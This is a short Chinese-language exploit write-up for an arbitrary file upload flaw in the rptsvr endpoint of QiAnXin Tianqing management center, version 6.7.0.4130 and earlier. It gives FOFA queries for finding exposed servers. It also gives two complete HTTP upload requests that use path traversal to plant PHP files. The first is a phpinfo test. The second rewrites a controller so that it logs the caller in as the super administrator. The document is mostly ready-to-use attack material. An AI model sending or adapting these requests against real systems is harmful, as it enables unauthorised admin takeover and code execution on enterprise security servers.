## 奇安信天擎rptsvr任意文件上传

奇安信 天擎管理中心 <=V6.7.0.4130 版本的rptsvr接口存在任意文件上传漏洞，可上传恶意至服务器，执行脚本文件。

## fofa
```
banner="QiAnXin web server" || banner="360 web server"  || body="appid\":\"skylar6" || body="/task/index/detail?id={item.id}" || body="已过期或者未授权，购买请联系4008-136-360"
```

## poc
```
POST /rptsvr/upload HTTP/1.1
Host: 
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_9_2) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/36.0.1944.0 Safari/537.36
Connection: close
Content-Length: 414
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8
Accept-Encoding: gzip, deflate, br
Accept-Language: en-US,en;q=0.5
Content-Type: multipart/form-data;boundary=---------------------------55433477442814818502792421460
Upgrade-Insecure-Requests: 1

-----------------------------55433477442814818502792421460
Content-Disposition: form-data; name="uploadfile"; filename="../../../application/api/controllers/TController2.php"
Content-Type: text/x-python

<?php
phpinfo();
?>
-----------------------------55433477442814818502792421460
Content-Disposition: form-data; name="token"

skylar_report
-----------------------------55433477442814818502792421460
```

![ee8643c18675a73d8d0a327cb110adde](images/Tr3bOe202d50b-2860-47b8-8670-07b015a5cc7f)

### 访问上传文件路径如下：

`http://xxxx/application/api/controllers/TController2.php`

![099c23949f851175f1e3306c0c102637](images/77oVz73b370c6-2c4f-4422-ada3-33ebf4a952b2)

### 上传权限绕过脚本

```
POST /rptsvr/upload HTTP/1.1
Host: 
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_9_2) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/36.0.1944.0 Safari/537.36
Connection: close
Content-Length: 414
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8
Accept-Encoding: gzip, deflate, br
Accept-Language: en-US,en;q=0.5
Content-Type: multipart/form-data;boundary=---------------------------55433477442814818502792421460
Upgrade-Insecure-Requests: 1

-----------------------------55433477442814818502792421460
Content-Disposition: form-data; name="uploadfile"; filename="../../../application/api/controllers/LogController.php"
Content-Type: text/x-python

<?php class LogController extends BaseApiController{ public function actionHeartbeat() {$user = ObjectFinder::find("UserLog")->getUserByName(UserLogic::DEFAULT_SUPER_ADMIN_NAME);var_dump($user);LoginLogic::getInstance()->loginByInfo(array("userName" => $user["username"],"userMail" => $user["id"]."_fake_mail@fake.com", "display" => $user["username"], "qid" => $user["id"], "realName" => $user["username"]));}}?>
-----------------------------55433477442814818502792421460
Content-Disposition: form-data; name="token"

skylar_report
-----------------------------55433477442814818502792421460
```

![CleanShot 2024-09-21 at 15.30.36@2x](images/CleanShot2024-09-21at15.30.36@2x.png)

![CleanShot 2024-09-21 at 15.31.54@2x](images/CleanShot2024-09-21at15.31.54@2x-6903925.png)
